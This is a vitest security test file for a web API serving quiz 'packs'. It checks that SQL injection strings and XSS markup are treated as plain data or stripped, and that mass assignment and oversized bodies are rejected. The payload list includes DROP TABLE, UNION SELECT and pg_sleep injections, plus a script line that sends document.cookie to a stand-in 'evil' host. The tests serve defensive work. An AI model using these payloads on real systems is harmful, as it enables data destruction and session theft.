import { afterAll, beforeAll, beforeEach, describe, expect, it } from "vitest";
import { createApp } from "../src/app.js";
import { connectTestDb, resetDb } from "./db.js";
import { ISSUER, call, getKey, packBody, tokens } from "./helpers.js";

const pool = await connectTestDb();

describe.skipIf(!pool)("injection and XSS (REQ21)", () => {
  const app = createApp({ pool: pool!, issuer: ISSUER, getKey, writeLimits: { createPacks: 1000, reports: 1000 } });
  let alice: string, bob: string;
  beforeAll(async () => {
    alice = await tokens.alice();
    bob = await tokens.bob();
  });
  beforeEach(() => resetDb(pool!));
  afterAll(() => pool!.end());

  const tableCount = async () => (await pool!.query("SELECT count(*)::int AS n FROM packs")).rows[0].n as number;

  const payloads = [
    "'; DROP TABLE packs; --",
    "' OR '1'='1",
    "\" OR \"\"=\"",
    "1; DELETE FROM packs WHERE '1'='1",
    "') UNION SELECT owner_id, id::text, 1 FROM packs --",
    "\\'; SELECT pg_sleep(5); --",
  ];

  it.each(payloads)("search text %j is only data", async (payload) => {
    await call(app, "post", "/api/content/packs", alice, packBody({ title: "Safe pack one" }));
    await call(app, "post", "/api/content/packs", bob, packBody({ title: "Bob pack" }));
    const res = await call(app, "get", `/api/content/packs?q=${encodeURIComponent(payload)}`, alice);
    expect(res.status).toBe(200);
    expect(res.body.items).toEqual([]);
    expect(await tableCount()).toBe(2);
  });

  it.each(payloads)("id %j in the path is rejected before reaching the database", async (payload) => {
    const res = await call(app, "get", `/api/content/packs/${encodeURIComponent(payload)}`, alice);
    expect(res.status).toBe(400);
    expect(res.body.error.code).toBe("invalid_id");
  });

  it.each(payloads)("text %j is stored as plain text", async (payload) => {
    const res = await call(app, "post", "/api/content/packs", alice, packBody({ title: `Title ${payload}`.slice(0, 80), description: payload }));
    expect(res.status).toBe(201);
    expect(res.body.description).toBe(payload.replace(/\s+/g, " ").trim());
    expect(await tableCount()).toBe(1);
  });

  it("does not let query parameters change the scope into SQL", async () => {
    const res = await call(app, "get", `/api/content/packs?scope=${encodeURIComponent("mine' OR 1=1 --")}`, alice);
    expect(res.status).toBe(400);
  });

  it("strips markup from every text field before it is stored", async () => {
    const res = await call(
      app,
      "post",
      "/api/content/packs",
      alice,
      packBody({
        title: "<img src=x onerror=alert(1)>Evil title",
        description: "<script>fetch('//evil/?c='+document.cookie)</script>Nice\n<b>pack</b>",
        questions: [{ text: "<svg onload=alert(1)>What is 2+2?", options: ["<b>4</b>", "<i>5</i>"], correctIndex: 0 }],
      }),
    );
    expect(res.status).toBe(201);
    expect(res.body.title).toBe("Evil title");
    expect(res.body.description).toBe("Nice\npack");
    expect(res.body.questions[0].text).toBe("What is 2+2?");
    expect(res.body.questions[0].options).toEqual(["4", "5"]);
    const { rows } = await pool!.query("SELECT title || description || (SELECT string_agg(text || options::text, '') FROM questions) AS all_text FROM packs");
    expect(rows[0].all_text).not.toMatch(/<\s*(script|img|svg|b|i)\b/i);
  });

  it("sends nosniff and no-store headers", async () => {
    const res = await call(app, "get", "/api/content/packs", alice);
    expect(res.headers["x-content-type-options"]).toBe("nosniff");
    expect(res.headers["cache-control"]).toBe("no-store");
    expect(res.headers["x-powered-by"]).toBeUndefined();
  });

  it("rejects bodies that try to set internal columns (mass assignment)", async () => {
    for (const field of [{ ownerId: "x" }, { status: "hidden" }, { id: "x" }, { hiddenReason: "auto" }, { createdAt: "2000-01-01" }]) {
      expect((await call(app, "post", "/api/content/packs", alice, packBody(field))).status).toBe(400);
    }
  });

  it("rejects oversized bodies", async () => {
    const res = await call(app, "post", "/api/content/packs", alice, packBody({ description: "a".repeat(300_000) }));
    expect(res.status).toBe(413);
  });
});
